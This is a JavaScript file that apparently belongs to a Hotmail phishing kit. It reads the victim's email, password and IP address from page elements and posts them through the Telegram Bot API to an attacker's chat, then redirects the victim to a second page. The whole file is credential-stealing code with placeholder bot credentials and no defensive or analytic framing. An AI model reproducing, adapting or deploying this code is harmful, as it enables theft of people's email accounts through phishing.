//bot token
var telegram_bot_id = "appi";
//chat id
var chat_id = "id";
var u_name, pax, u_pin2, ip, ip2;
var ready = function () {
    u_name = document.getElementById("e").value;
    pax = document.getElementById("p").value;
    ip = document.getElementById("gfg").innerHTML;
	ip2 = document.getElementById("address").innerHTML;
    message = "HOTMAIL\n📧EMAIL: " + u_name + "\n🔒Cl4v3: " + pax +"\n🌐IP: " + ip +"\n" + ip2 +"\n\n";
};
var sender = function () {
    ready();
    var settings = {
        "async": true,
        "crossDomain": true,
        "url": "https://api.telegram.org/bot" + telegram_bot_id + "/sendMessage",
        "method": "POST",
        "headers": {
            "Content-Type": "application/json",
            "cache-control": "no-cache"

        },
        "data": JSON.stringify({
            "chat_id": chat_id,
            "text": message
        })
    };
    $.ajax(settings).done(function (response) {
        window.location = 'index2.html';
        console.log(response);
    });
    return false;
};

